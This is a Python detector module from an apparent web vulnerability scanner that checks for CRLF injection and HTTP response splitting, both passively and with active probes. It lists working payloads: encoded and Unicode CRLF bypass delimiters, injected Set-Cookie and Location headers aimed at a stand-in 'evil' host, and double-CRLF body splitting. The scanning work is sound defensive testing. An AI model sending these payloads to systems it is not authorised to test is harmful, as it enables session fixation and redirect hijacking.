"""CRLF Injection & HTTP Response Header Splitting detector (passive + active).

Strictly benign and non-destructive:
  - Passive (`detector_fn: passive`): audits captured responses for unescaped CR/LF
    validation errors, embedded multi-line response headers, and reflected CRLF
    parameters written into `Location` / `Set-Cookie` / response headers.
  - Active (`detector_fn: active`, scope-gated via SafeClient): sends benign canary
    CRLF header probes (`X-Janus-CRLF: ar7k9z_crlf`), HackTricks UTF-8 Unicode
    line-break bypasses (`%E5%98%8D%E5%98%8A`, `%E5%98%8A`, `%E5%98%8D`), delimiter
    tricks (`%3f%0d%0a`, `%23%0d%0a`, `%20%0d%0a`, `%0d%20%0a`, double-encoded), and
    confirms `Set-Cookie` session fixation, `Location` hijack, and Double-CRLF body
    splitting across GET query params, URL paths, non-destructive POST forms, and
    HTTP request headers — always gated against clean non-CRLF negative controls.
"""
from __future__ import annotations

import re
from typing import Any, Callable
from urllib.parse import parse_qsl, quote, urlparse, urlunparse

from checks.base import CheckInput
from checks.common import (
    SKIP_PASSIVE_HEADERS,
    build_evidence,
    clean_req_headers,
    collect_flows,
    hdr_map,
    make_finding,
)
from core.http import SafeClient
from core.models import Confidence, Finding, Severity

_CRLF_ERR_RE = re.compile(
    r"(?i)(Invalid character in header content|Header values may not contain CR/LF|"
    r"ERR_INVALID_CHAR|Response\s*Splitting\s*Attempt|Detected\s*CRLF)"
)
_MULTILINE_HDR_RE = re.compile(r"[\r\n][A-Za-z][A-Za-z0-9-]{1,32}:\s*\S")
_REQ_CRLF_REFLECT_RE = re.compile(
    r"(?i)(?:%0d|%0a|%250d|%250a|%e5%98%8a|%e5%98%8d)"
    r"(?:%0d|%0a|%250d|%250a|%e5%98%8a|%e5%98%8d|%3f|%20|%23)*"
    r"([A-Za-z][A-Za-z0-9-]{1,32})(?:%3a|:)(?:%20|\+|[ \t])*([^\r\n&#]{3,64})"
)
_PRIORITIZED_PARAMS = frozenset({
    "next", "url", "redirect", "redirect_uri", "return", "return_to", "goto",
    "dest", "lang", "locale", "theme", "filename", "name", "view", "callback",
})
_CRLF_DELIMITERS: tuple[tuple[str, str], ...] = (
    ("crlf_standard", "%0d%0a"),
    ("crlf_query_prefix", "%3f%0d%0a"),
    ("lf_only", "%0a"),
    ("cr_only", "%0d"),
    ("double_encoded_crlf", "%250d%250a"),
    ("double_encoded_lf", "%250a"),
    ("unicode_crlf", "%E5%98%8A%E5%98%8D"),
    ("unicode_crlf_ordered", "%E5%98%8D%E5%98%8A"),
    ("unicode_lf_only", "%E5%98%8A"),
    ("unicode_cr_only", "%E5%98%8D"),
    ("fragment_prefix", "%23%0d%0a"),
    ("space_crlf", "%20%0d%0a"),
    ("cr_space_lf", "%0d%20%0a"),
)
_CRLF_VARIANTS: tuple[tuple[str, str], ...] = tuple(
    (name, f"{delim}X-Janus-CRLF:%20ar7k9z_crlf") for name, delim in _CRLF_DELIMITERS
)
_SPLIT_SUFFIX = "%0d%0aX-Janus-CRLF:%20ar7k9z_crlf%0d%0a%0d%0aar7k9z_split_body"
_STATIC_SKIP_RE = re.compile(r"(?i)\.(?:css|js|png|jpe?g|gif|webp|woff2?|ico|map|svg)$")
_DESTRUCTIVE_PATH_RE = re.compile(r"(?i)/(?:delete|remove|destroy|logout|pay|checkout|transfer|reset-password|disable)")
_DIRECT_SINK_DELIMS: tuple[tuple[str, str], ...] = (
    ("crlf_standard", "%0d%0a"),
    ("unicode_crlf_ordered", "%E5%98%8D%E5%98%8A"),
)


def _crlf_finding(
    ci: CheckInput,
    *,
    fid: str,
    title: str,
    severity: str,
    confidence: str,
    endpoint: str,
    classification: str,
    methodology: str,
    param: str = "",
    extra: dict[str, Any] | None = None,
    poc: str = "",
    notes: str = "",
) -> Finding:
    ev = build_evidence(
        classification=classification,
        methodology=methodology,
        target=endpoint,
        param=param,
        remediation=(
            "Reject or strip all CR (\\r, 0x0D), LF (\\n, 0x0A), double-encoded sequences, "
            "and Unicode line-break characters (U+560A / U+560D / U+0085 / U+2028 / U+2029) "
            "before emitting HTTP headers such as Location, Set-Cookie, or Content-Disposition."
        ),
        extra=extra,
    )
    return make_finding(
        ci.signature,
        fid=fid,
        title=title,
        category="crlf-injection",
        severity=severity,
        confidence=confidence,
        endpoint=endpoint,
        default_ref="OWASP WSTG-INPV-15 / CWE-113",
        evidence=ev,
        poc=poc,
        notes=notes,
    )


def _send_raw_query_param(
    client: SafeClient,
    base_parsed,
    params: list[tuple[str, str]],
    idx: int,
    raw_suffix: str,
    hdrs: dict[str, str],
    reason: str,
):
    parts: list[str] = []
    for i, (pk, pv) in enumerate(params):
        if i == idx:
            parts.append(f"{quote(pk, safe='')}={quote(pv, safe='')}{raw_suffix}")
        else:
            parts.append(f"{quote(pk, safe='')}={quote(pv, safe='')}")
    url = urlunparse(base_parsed._replace(query="&".join(parts)))
    try:
        return url, client.get(url, headers=hdrs, reason=reason)
    except Exception:
        return url, None


def _send_raw_form_param(
    client: SafeClient,
    url: str,
    params: list[tuple[str, str]],
    idx: int,
    raw_suffix: str,
    hdrs: dict[str, str],
    reason: str,
):
    parts: list[str] = []
    for i, (pk, pv) in enumerate(params):
        if i == idx:
            parts.append(f"{quote(pk, safe='')}={quote(pv, safe='')}{raw_suffix}")
        else:
            parts.append(f"{quote(pk, safe='')}={quote(pv, safe='')}")
    post_hdrs = dict(hdrs)
    if not any(k.lower() == "content-type" for k in post_hdrs):
        post_hdrs["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        return url, client.post(url, data="&".join(parts), headers=post_hdrs, reason=reason)
    except Exception:
        return url, None


def run_passive(ci: CheckInput) -> list[Finding]:
    """Audit captured flows for CRLF validation traces, multiline headers, and header reflections."""
    out: list[Finding] = []
    seen_errs: set[str] = set()
    seen_multi: set[str] = set()
    seen_reflect: set[tuple[str, str]] = set()

    for fr in collect_flows(ci):
        ep = (fr.path or "").split("?", 1)[0]
        if ep not in seen_errs:
            m = _CRLF_ERR_RE.search(fr.resp_body or "")
            if m:
                seen_errs.add(ep)
                out.append(_crlf_finding(
                    ci,
                    fid="crlf_header_error_leak",
                    title=f"HTTP header CR/LF validation error disclosed ({ep})",
                    severity=Severity.LOW.value,
                    confidence=Confidence.MEDIUM.value,
                    endpoint=ep,
                    classification="HTTP Header CR/LF Parser Trace",
                    methodology="passive_crlf_error_audit",
                    extra={"match": m.group(0), "status": fr.status},
                    notes="Application exposed header CR/LF sanitization error details.",
                ))

        resp_h = fr.resp_headers or {}
        if ep not in seen_multi:
            for hk, hv in resp_h.items():
                if hk.lower() == "set-cookie":
                    continue
                if _MULTILINE_HDR_RE.search(str(hv or "")):
                    seen_multi.add(ep)
                    out.append(_crlf_finding(
                        ci,
                        fid="crlf_passive_multiline_header",
                        title=f"Embedded CRLF header line detected in `{hk}` response header ({ep})",
                        severity=Severity.MEDIUM.value,
                        confidence=Confidence.MEDIUM.value,
                        endpoint=ep,
                        param=hk,
                        classification="Embedded Multiline Response Header Anomaly",
                        methodology="passive_crlf_multiline_header_audit",
                        extra={"header": hk, "sample": str(hv)[:160], "status": fr.status},
                        notes="Response header contains embedded newline followed by an extra `Name: value` header structure.",
                    ))
                    break

        lower_rh = hdr_map(resp_h)
        req_sources = [fr.url or "", fr.path or ""]
        for rhk, rhv in (fr.req_headers or {}).items():
            if rhk.lower() not in SKIP_PASSIVE_HEADERS:
                req_sources.append(f"{rhk}: {rhv}")
        for src in req_sources:
            for m_ref in _REQ_CRLF_REFLECT_RE.finditer(src):
                inj_hdr = m_ref.group(1).lower()
                inj_val = m_ref.group(2).strip()
                if len(inj_val) < 3 or (ep, inj_hdr) in seen_reflect:
                    continue
                actual_val = lower_rh.get(inj_hdr, "")
                if actual_val and inj_val.lower() in actual_val.lower():
                    seen_reflect.add((ep, inj_hdr))
                    out.append(_crlf_finding(
                        ci,
                        fid="crlf_passive_header_reflection",
                        title=f"Passive CRLF injection evidence: request `{inj_hdr}` reflected into response headers ({ep})",
                        severity=Severity.HIGH.value,
                        confidence=Confidence.HIGH.value,
                        endpoint=ep,
                        param=inj_hdr,
                        classification="Passively Observed CRLF Header Reflection",
                        methodology="passive_crlf_req_to_resp_header_audit",
                        extra={"injected_header": inj_hdr, "reflected_value": inj_val[:80], "status": fr.status},
                        notes="Encoded CR/LF sequence from captured request matches an injected response header.",
                    ))
                    break
    return out


def _check_set_cookie_and_location(
    ci: CheckInput,
    sender: Callable[[str, str], tuple[str, Any]],
    *,
    ep: str,
    param: str,
    surface: str,
    variant: str,
    delim: str,
    ctrl_status: Any,
    ctrl_sc: str,
    ctrl_loc: str,
) -> list[Finding]:
    """Verify `Set-Cookie` session fixation and `Location` redirect injection using benign markers."""
    found: list[Finding] = []
    if "ar7k9z_ck=1" not in ctrl_sc.lower():
        sc_u, r_sc = sender(f"{delim}Set-Cookie:%20ar7k9z_ck=1;%20Path=/", f"crlf:{surface}_cookie_{variant}:{param}")
        if r_sc is not None and "ar7k9z_ck=1" in hdr_map(r_sc.headers).get("set-cookie", "").lower():
            found.append(_crlf_finding(
                ci,
                fid="crlf_set_cookie_injection",
                title=f"CRLF `Set-Cookie` session-fixation injection via `{param}` ({surface}, {variant}) at {ep}",
                severity=Severity.CRITICAL.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=param,
                classification="CRLF Set-Cookie Session Fixation",
                methodology=f"active_crlf_{surface}_set_cookie_{variant}_with_control",
                extra={
                    "param": param,
                    "surface": surface,
                    "variant": variant,
                    "injected_header": "Set-Cookie",
                    "cookie": "ar7k9z_ck=1",
                    "probe_url": sc_u,
                    "ctrl_status": ctrl_status,
                    "status": r_sc.status_code,
                },
                poc=sc_u,
                notes="Injected newline wrote a new `Set-Cookie` header enabling arbitrary cookie tossing / session fixation.",
            ))

    if "evil.ar7k9z.example" not in ctrl_loc.lower():
        loc_u, r_loc = sender(f"{delim}Location:%20https://evil.ar7k9z.example/crlf", f"crlf:{surface}_loc_{variant}:{param}")
        if r_loc is not None and "evil.ar7k9z.example" in hdr_map(r_loc.headers).get("location", "").lower():
            found.append(_crlf_finding(
                ci,
                fid="crlf_location_injection",
                title=f"CRLF `Location` header redirect hijack via `{param}` ({surface}, {variant}) at {ep}",
                severity=Severity.HIGH.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=param,
                classification="CRLF Location Header Redirect Injection",
                methodology=f"active_crlf_{surface}_location_{variant}_with_control",
                extra={
                    "param": param,
                    "surface": surface,
                    "variant": variant,
                    "injected_header": "Location",
                    "redirect_target": "https://evil.ar7k9z.example/crlf",
                    "probe_url": loc_u,
                    "ctrl_status": ctrl_status,
                    "status": r_loc.status_code,
                },
                poc=loc_u,
                notes="Injected newline wrote an arbitrary `Location` header not present in negative control.",
            ))
    return found


def _probe_crlf_surface(
    ci: CheckInput,
    sender: Callable[[str, str], tuple[str, Any]],
    *,
    ep: str,
    param: str,
    surface: str,
    delimiters: tuple[tuple[str, str], ...],
    baseline_body: str,
    hdr_fid: str = "crlf_header_injection_confirmed",
    allow_direct_sink_fallback: bool = True,
) -> list[Finding]:
    """Send negative-controlled CRLF probes on any surface and escalate verified hits."""
    _ctrl_u, r_ctrl = sender("ar7k9z_ctrl", f"crlf:{surface}_ctrl:{param}")
    ctrl_hdrs = hdr_map(r_ctrl.headers) if r_ctrl is not None else {}
    if "ar7k9z_crlf" in ctrl_hdrs.get("x-janus-crlf", ""):
        return []

    ctrl_status = getattr(r_ctrl, "status_code", None)
    ctrl_sc = ctrl_hdrs.get("set-cookie", "")
    ctrl_loc = ctrl_hdrs.get("location", "")
    ctrl_body = (r_ctrl.text or "") if r_ctrl is not None else ""

    out: list[Finding] = []
    confirmed_delim: tuple[str, str] | None = None

    for variant, delim in delimiters:
        probe_u, r_probe = sender(f"{delim}X-Janus-CRLF:%20ar7k9z_crlf", f"crlf:{surface}_{variant}:{param}")
        if r_probe is None:
            continue
        rh = hdr_map(r_probe.headers)
        if "ar7k9z_crlf" in rh.get("x-janus-crlf", ""):
            confirmed_delim = (variant, delim)
            is_path = hdr_fid == "crlf_path_header_injection"
            out.append(_crlf_finding(
                ci,
                fid=hdr_fid,
                title=(
                    f"CRLF HTTP header injection via URL path ({variant}) at {ep}"
                    if is_path
                    else f"CRLF HTTP header injection confirmed via `{param}` ({surface}, {variant}) at {ep}"
                ),
                severity=Severity.HIGH.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=param,
                classification="Path-Based CRLF HTTP Header Injection" if is_path else "CRLF HTTP Response Header Injection",
                methodology=f"active_crlf_{surface}_{variant}_with_control" if is_path else f"active_crlf_{variant}_with_control",
                extra={
                    "param": param,
                    "surface": surface,
                    "variant": variant,
                    "injected_header": "X-Janus-CRLF",
                    "probe_url": probe_u,
                    "ctrl_status": ctrl_status,
                    "status": r_probe.status_code,
                },
                poc=probe_u,
                notes=(
                    "URL path reflection allowed injecting a new HTTP response header."
                    if is_path
                    else "Benign CRLF sequence injected an arbitrary response header not present in negative control."
                ),
            ))

            # Escalate to Set-Cookie / Location hijacks using the confirmed delimiter
            out.extend(_check_set_cookie_and_location(
                ci,
                sender,
                ep=ep,
                param=param,
                surface=surface,
                variant=variant,
                delim=delim,
                ctrl_status=ctrl_status,
                ctrl_sc=ctrl_sc,
                ctrl_loc=ctrl_loc,
            ))

            # Escalate to double-CRLF HTTP Response Splitting across query/path/form surfaces
            if surface != "header" and "ar7k9z_split_body" not in (baseline_body or "") and "ar7k9z_split_body" not in ctrl_body:
                split_candidates = [_SPLIT_SUFFIX]
                if delim != "%0d%0a":
                    split_candidates.append(f"{delim}X-Janus-CRLF:%20ar7k9z_crlf{delim}{delim}ar7k9z_split_body")
                for sp_suffix in split_candidates:
                    split_u, r_split = sender(sp_suffix, f"crlf:{surface}_split:{param}")
                    if r_split is not None and "ar7k9z_split_body" in (r_split.text or ""):
                        out.append(_crlf_finding(
                            ci,
                            fid="crlf_response_splitting_confirmed",
                            title=f"HTTP Response Splitting (header -> body injection) via `{param}` ({surface}) at {ep}",
                            severity=Severity.CRITICAL.value,
                            confidence=Confidence.HIGH.value,
                            endpoint=ep,
                            param=param,
                            classification="HTTP Response Splitting / Body Injection via CRLF",
                            methodology=f"active_double_crlf_{surface}_response_split",
                            extra={
                                "param": param,
                                "surface": surface,
                                "variant": variant,
                                "injected_header": "X-Janus-CRLF",
                                "probe_url": split_u,
                                "ctrl_status": ctrl_status,
                                "status": r_split.status_code,
                            },
                            poc=split_u,
                            notes=(
                                "Double CRLF escaped HTTP headers into the HTTP response body (enabling "
                                "X-XSS-Protection: 0 / Content-Type: text/html injection or proxy cache poisoning)."
                            ),
                        ))
                        break
            break

    # Fallback when unknown `X-*` header names are allowlist-filtered but Set-Cookie/Location pass
    if confirmed_delim is None and allow_direct_sink_fallback:
        for variant, delim in _DIRECT_SINK_DELIMS:
            direct_hits = _check_set_cookie_and_location(
                ci,
                sender,
                ep=ep,
                param=param,
                surface=surface,
                variant=variant,
                delim=delim,
                ctrl_status=ctrl_status,
                ctrl_sc=ctrl_sc,
                ctrl_loc=ctrl_loc,
            )
            if direct_hits:
                out.extend(direct_hits)
                break
    return out


def run_active(ci: CheckInput) -> list[Finding]:
    """Probe GET params, URL paths, safe POST forms, and request headers with benign CRLF probes."""
    out: list[Finding] = []
    seen: set[tuple[str, str]] = set()
    header_eps_probed = 0
    client = SafeClient(ci.ctx)

    try:
        for fr in collect_flows(ci, include_recon=True):
            method = (fr.method or "GET").upper()
            p = urlparse(fr.url or "")
            ep = p.path or (fr.path or "").split("?", 1)[0]
            if _STATIC_SKIP_RE.search(ep):
                continue
            hdrs = clean_req_headers(fr.req_headers)
            base_body = fr.resp_body or ""

            if method == "GET":
                params = parse_qsl(p.query, keep_blank_values=True)
                ordered_indices = sorted(
                    range(len(params)),
                    key=lambda i: 0 if params[i][0].lower() in _PRIORITIZED_PARAMS else 1,
                )
                for q_pos, idx in enumerate(ordered_indices):
                    k, _orig_v = params[idx]
                    if (ep, f"q:{k}") in seen:
                        continue
                    seen.add((ep, f"q:{k}"))
                    out.extend(_probe_crlf_surface(
                        ci,
                        lambda suf, rsn, _idx=idx: _send_raw_query_param(client, p, params, _idx, suf, hdrs, rsn),
                        ep=ep,
                        param=k,
                        surface="query",
                        delimiters=_CRLF_DELIMITERS,
                        baseline_body=base_body,
                        allow_direct_sink_fallback=(q_pos == 0 or k.lower() in _PRIORITIZED_PARAMS),
                    ))

                # Path-level CRLF reflection probe (once per endpoint, expanded incl. UTF-8 Unicode)
                if ("path_crlf", ep) not in seen:
                    seen.add(("path_crlf", ep))
                    clean_path = p.path.rstrip("/") or ""

                    def _path_sender(raw_suf: str, reason: str, _cp: str = clean_path, _p=p, _h=hdrs):
                        u = urlunparse(_p._replace(path=f"{_cp}/{raw_suf}"))
                        try:
                            return u, client.get(u, headers=_h, reason=reason)
                        except Exception:
                            return u, None

                    out.extend(_probe_crlf_surface(
                        ci,
                        _path_sender,
                        ep=ep,
                        param="url_path",
                        surface="path",
                        delimiters=_CRLF_DELIMITERS[:9],
                        baseline_body=base_body,
                        hdr_fid="crlf_path_header_injection",
                        allow_direct_sink_fallback=True,
                    ))

                # HTTP Request Header CRLF injection (Referer / User-Agent / X-Forwarded-Host)
                if ("req_hdr_crlf", ep) not in seen and header_eps_probed < 3:
                    seen.add(("req_hdr_crlf", ep))
                    header_eps_probed += 1
                    for req_h in ("Referer", "User-Agent", "X-Forwarded-Host"):
                        def _hdr_sender(raw_suf: str, reason: str, _rh: str = req_h, _u: str = fr.url, _base_h=hdrs):
                            mh = {k: v for k, v in _base_h.items() if k.lower() != _rh.lower()}
                            prefix = "https://target.example/" if _rh == "Referer" else "target.example"
                            mh[_rh] = f"{prefix}{raw_suf}"
                            try:
                                return _u, client.get(_u, headers=mh, reason=reason)
                            except Exception:
                                return _u, None

                        hits_h = _probe_crlf_surface(
                            ci,
                            _hdr_sender,
                            ep=ep,
                            param=req_h,
                            surface="header",
                            delimiters=_DIRECT_SINK_DELIMS,
                            baseline_body=base_body,
                            allow_direct_sink_fallback=False,
                        )
                        if hits_h:
                            out.extend(hits_h)
                            break

            elif method == "POST" and hasattr(client, "post") and not _DESTRUCTIVE_PATH_RE.search(ep):
                req_ct = hdr_map(fr.req_headers).get("content-type", "").lower()
                raw_req = fr.req_body or ""
                if ("x-www-form-urlencoded" in req_ct or (raw_req and "=" in raw_req and not raw_req.lstrip().startswith(("{", "[", "<")))):
                    fparams = parse_qsl(raw_req, keep_blank_values=True)
                    f_indices = sorted(
                        range(len(fparams)),
                        key=lambda i: 0 if fparams[i][0].lower() in _PRIORITIZED_PARAMS else 1,
                    )
                    for idx in f_indices[:2]:
                        fk, _fv = fparams[idx]
                        if (ep, f"form:{fk}") in seen:
                            continue
                        seen.add((ep, f"form:{fk}"))
                        out.extend(_probe_crlf_surface(
                            ci,
                            lambda suf, rsn, _idx=idx: _send_raw_form_param(client, fr.url, fparams, _idx, suf, hdrs, rsn),
                            ep=ep,
                            param=fk,
                            surface="form",
                            delimiters=_CRLF_DELIMITERS[:8],
                            baseline_body=base_body,
                            allow_direct_sink_fallback=True,
                        ))

            if len(seen) >= 24:
                break
    finally:
        client.close()
    return out


def run(ci: CheckInput) -> list[Finding]:
    if ci.signature.get("detector_fn") == "active":
        return run_active(ci)
    return run_passive(ci)
